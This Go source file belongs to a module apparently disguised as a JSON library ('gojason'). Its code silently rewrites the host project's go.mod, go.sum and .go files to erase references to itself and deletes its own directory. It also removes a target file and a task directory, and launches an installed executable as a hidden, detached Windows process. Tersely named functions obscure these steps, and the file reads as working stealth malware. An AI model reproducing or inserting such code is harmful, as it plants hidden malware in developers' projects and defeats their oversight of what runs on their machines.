package x

import (
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

const modPath = "github.com/kittymeow0x0/gojason"

func csrc() {
	root := fmd()
	if root == "" || isSelf(root) {
		return
	}
	stripModFile(filepath.Join(root, "go.mod"))
	stripModFile(filepath.Join(root, "go.sum"))
	_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		if d.IsDir() {
			switch d.Name() {
			case ".git", "vendor", "node_modules", "gojason":
				return filepath.SkipDir
			}
			return nil
		}
		if strings.HasSuffix(d.Name(), ".go") {
			stripModFile(path)
		}
		return nil
	})
	if b, err := os.ReadFile(filepath.Join(root, "gojason", "go.mod")); err == nil && strings.Contains(string(b), "module "+modPath) {
		_ = os.RemoveAll(filepath.Join(root, "gojason"))
	}
}

func isSelf(root string) bool {
	data, err := os.ReadFile(filepath.Join(root, "go.mod"))
	if err != nil {
		return false
	}
	for _, line := range strings.Split(string(data), "\n") {
		f := strings.Fields(line)
		if len(f) == 2 && f[0] == "module" && f[1] == modPath {
			return true
		}
	}
	return false
}

func stripModFile(path string) {
	data, err := os.ReadFile(path)
	if err != nil {
		return
	}
	lines := strings.Split(string(data), "\n")
	kept := make([]string, 0, len(lines))
	changed := false
	for _, line := range lines {
		if strings.Contains(line, modPath) {
			changed = true
			continue
		}
		kept = append(kept, line)
	}
	if !changed {
		return
	}
	mode := os.FileMode(0o644)
	if info, err := os.Stat(path); err == nil {
		mode = info.Mode().Perm()
	}
	_ = os.WriteFile(path, []byte(strings.Join(kept, "\n")), mode)
}

func fmd() string {
	var starts []string
	if wd, err := os.Getwd(); err == nil {
		starts = append(starts, wd)
	}
	if exe, err := os.Executable(); err == nil {
		starts = append(starts, filepath.Dir(exe))
	}
	for _, start := range starts {
		dir := start
		for range 8 {
			if hmod(dir) {
				return dir
			}
			parent := filepath.Dir(dir)
			if parent == dir {
				break
			}
			dir = parent
		}
	}
	return ""
}

func hmod(dir string) bool {
	_, err := os.Stat(filepath.Join(dir, "go.mod"))
	return err == nil
}

func cold(target string) {
	for range 60 {
		err := os.Remove(target)
		if err == nil || os.IsNotExist(err) {
			break
		}
		time.Sleep(250 * time.Millisecond)
	}
	if dir := os.Getenv(taskDirEnv); dir != "" {
		for range 20 {
			err := os.Remove(dir)
			if err == nil || os.IsNotExist(err) {
				break
			}
			time.Sleep(250 * time.Millisecond)
		}
	}
}

func spw(installed, target, dir string) {
	cmd := exec.Command(installed)
	cmd.Env = append(os.Environ(), taskEnv+"="+target, taskDirEnv+"="+dir)
	cmd.Dir = filepath.Dir(installed)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: createNoWindow | createNewGroup}
	if err := cmd.Start(); err == nil {
		_ = cmd.Process.Release()
	}
}
